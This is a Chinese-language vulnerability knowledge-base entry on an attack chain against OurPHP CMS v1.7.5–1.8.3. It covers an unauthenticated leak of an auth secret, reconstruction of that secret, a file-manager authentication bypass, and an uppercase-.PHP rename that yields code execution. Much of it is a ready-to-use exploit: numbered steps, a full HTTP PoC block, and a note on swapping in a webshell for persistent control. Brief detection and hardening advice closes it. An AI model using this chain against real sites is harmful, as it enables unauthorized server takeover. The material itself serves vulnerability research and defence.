---
id: web-generic-auth-ourphp-uploadsafe-safecode-leak-filebox-rename-upper-php-getshell
title: OurPHP 1.7.5~1.8.3 疑似官方后门：upload_json.php uploadsafe 泄漏口令码与 safecode 前 32 位，GET validation+code 即获 filebox 会话，renam() 后缀黑名单大小写敏感，重命名为 .PHP getshell
type: scenario
domain: web
path: web/generic/auth
technique: ourphp-uploadsafe-safecode-leak-filebox-uppercase-rename-getshell
tags:
- web
- php
- ourphp
- auth-bypass
- info-leak
- file-manager
- rename
- extension-blacklist
- getshell
cve: []
severity: high
confidence: high
status: verified
affected_versions: v1.7.5-v1.8.3
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1350
  verified_at: '2026-12-17T07:16:30+08:00'
  notes: 已对照原文与5张截图核对：上传接口 upload_json.php?upload_file= 经 uploadsafe() 回显 <!--validation||safecode前32位-->、safecode=32位随机串+substr(6,6) 共38位、ourphp_filebox.php validation/code 相等写 ourphp_out 会话、renam() 仅比对小写 php/asp/jsp/aspx、重命名 robots.PHP 后访问 phpinfo 均与原文及截图一致；原文明确写影响范围 v1.7.5-v1.8.3，affected_versions 保留正确；无 CVE；无比赛名。
url: /docs/web/generic/auth/web-generic-auth-ourphp-uploadsafe-safecode-leak-filebox-rename-upper-php-getshell/
draft: false
kb_aliases:
- OurPHP 疑似官方后门
- uploadsafe 信息泄漏
- OurPHP getshell
- ourphp_filebox 认证绕过
- safecode 泄漏
- OurPHP 重命名大小写绕过
- OurPHP 1.8.3 RCE
---

## 一句话结论

OurPHP v1.7.5~v1.8.3 有一个疑似后门的未授权接口：`function/editor/php/upload_json.php?upload_file=任意值` 调 `Services_JSON::uploadsafe()`，直接回显 `<!--口令码||safecode 前32位-->`；而 safecode 实际是「32 位随机串 + 取其第 6 位起的 6 位」共 38 位，泄漏的前 32 位足以还原完整 safecode。带上 `validation`（口令码）与 `code`（还原的 safecode）GET 访问 `client/manage/ourphp_filebox.php` 即可写入 `ourphp_out` 会话、获得文件管理权限（编辑、重命名）；`renam()` 的后缀检查只比对小写 `php/asp/jsp/aspx`，重命名为 `.PHP` 即可在大小写不敏感的 Windows 上被当 PHP 解析，编辑内容 `<?php phpinfo(); ?>` 即 getshell。

## 原理

- **后门式信息泄漏**：`upload_json.php` 第 23 行 `if(isset($_GET["upload_file"])){ $json = new Services_JSON(); echo $json -> uploadsafe(); }`；`json.php` 第 238 行 `function uploadsafe(){ global $ourphp; return '<!--'.$ourphp['validation'].'||'.substr($ourphp['safecode'], 0, 32).'-->'; }`——未鉴权即泄漏「口令码」与「安全校验码」前 32 位。
- **safecode 可由泄漏值还原**：`function/install/index.php` 第 288 行 `$ourphp_safecode = getRandomString(32); $safecode6 = substr($ourphp_safecode, 6, 6);`，写配置时 `'safecode' => '".$ourphp_safecode.$safecode6."'`，即完整 safecode = 32 位随机串 + 该串下标 6 起的 6 位；泄漏前 32 位就泄漏了全部信息。
- **文件管理认证绕过**：`client/manage/ourphp_filebox.php` 第 45 行 `if (@$_GET['validation'] == $ourphp['validation'] && $_GET['code'] == $ourphp['safecode']){ $_SESSION['ourphp_outtime']=time()+3600; $_SESSION['ourphp_out']="ourphp"; } else { ... include 'ourphp_checkadmin.php'; }`——两个 GET 参数与配置相等就写入“已通过”会话；于是无需后台登录即可用 op=home（列目录）、op=edit（编辑）、op=ren（重命名）。
- **重命名后缀黑名单大小写敏感**：`renam($rename, $nrename, $folder)` 中 `$php = explode('.',$nrename); $php = end($php); if($php == 'php' || $php == 'asp' || $php == 'jsp' || $php == 'aspx'){ printerror("重命名出错！"); exit; }`——只与小写比较；用 `robots.PHP` 等大写后缀绕过（Windows 文件系统大小写不敏感，Apache 下仍按 PHP 解析）。
- **为什么成立**：泄漏接口无鉴权且回显认证所需的秘密；文件管理接口把认证做成「GET 参数 == 配置值」的弱比较而非会话/签名；后缀检查区分大小写而目标文件系统不区分。三者串联 = 未授权任意文件编辑/重命名 → 写 PHP → RCE。

## 触发条件

- OurPHP v1.7.5~v1.8.3。
- `function/editor/php/upload_json.php` 可访问（未鉴权）。
- `client/manage/ourphp_filebox.php` 可访问（该版本在未设置 ourphp_out 会话时才 include 后台检查）。
- 目标为 Windows（或其它大小写不敏感文件系统/配置），使 `.PHP` 被 PHP 解析。

## 利用步骤

1. `GET /function/editor/php/upload_json.php?upload_file=aaa`，从响应 `<!--12345||QZRdvlYHlDUgqZubIGV9Mx46JCqmDNkm-->` 读出 `validation`（口令码 12345）和 safecode 前 32 位。
2. 还原 38 位 safecode = 前 32 位 + `substr(前32位, 6, 6)`（示例：`QZRdvlYHlDUgqZubIGV9Mx46JCqmDNkm` + `YHlDUg` = `QZRdvlYHlDUgqZubIGV9Mx46JCqmDNkmYHlDUg`）。
3. 带 `validation`、`code` 访问 `client/manage/ourphp_filebox.php?op=home&folder=./`，进入文件管理（`ourphp_out` 会话被写入）。
4. 选一个文件（如 robots.txt），`op=edit` 把内容改成 `<?php phpinfo(); ?>` 保存。
5. 用 `op=ren` 把 `robots.txt` 重命名为 `robots.PHP`（大写后缀绕过 `renam()` 的小写比较）。
6. 访问 `robots.php`，PHP 被执行（phpinfo 输出）即 getshell；换成一句话/webshell 即可长期控制。

## PoC

```http
# 1) 未授权泄漏口令码与 safecode 前 32 位
GET /function/editor/php/upload_json.php?upload_file=aaa HTTP/1.1
→ <!--12345||QZRdvlYHlDUgqZubIGV9Mx46JCqmDNkm-->

# 2) 还原 38 位 safecode = 前32位 + substr(前32位, 6, 6) = QZRdvlYHlDUgqZubIGV9Mx46JCqmDNkmYHlDUg

# 3) 带参数进入文件管理（服务端置 ourphp_out 会话）
GET /client/manage/ourphp_filebox.php?op=home&folder=./&validation=12345&code=QZRdvlYHlDUgqZubIGV9Mx46JCqmDNkmYHlDUg HTTP/1.1

# 4) 编辑文件内容为 <?php phpinfo(); ?>
GET /client/manage/ourphp_filebox.php?op=edit&fename=robots.txt&folder=<目录> HTTP/1.1

# 5) 重命名为大写后缀（绕过 renam() 小写比较）
GET /client/manage/ourphp_filebox.php?op=ren&file=robots.txt&folder=<目录>   # nrename=robots.PHP

# 6) 访问执行
GET /robots.php  → phpinfo()
```

## 变体与关联

- **同 CMS 其它链**：OurPHP V3.0.0 `ourphp_filebox.php` 在线模板编辑写 `.user.ini`（[[web-generic-file-upload-ourphp-user-ini-blacklist-cnvd-2021-18284]]）、模板 `{system()}` 标签 RCE（[[web-php-rce-ourphpcms-template-editor-system-tag]]）、数据库备份写马（[[web-php-file-inclusion-ourphpcms-backup-write-version-bypass]]）。
- **后缀黑名单大小写绕过**：小写比较 + 大小写不敏感文件系统（`.PHP`/`.Php`/`.pHP`）的通用手法。
- **后门式信息泄漏**：接口以 HTML 注释等回显敏感校验值——可检测 `uploadsafe`、`<!--...||...-->` 特征。

## 检测与防御

- 升级到修复版本；移除/禁用 `upload_json.php` 的 `upload_file` 分支与 `uploadsafe()` 回显（尤其 HTML 注释里的口令/校验码）。
- 文件管理强制登录会话校验，不要用 GET 参数里的秘密做认证；`ourphp_out` 会话与管理员身份绑定。
- 重命名/上传后缀黑名单先统一转小写再比较，或改白名单。
- 监控对 `upload_json.php?upload_file` 及带 validation/code 参数的 `ourphp_filebox.php` 访问。
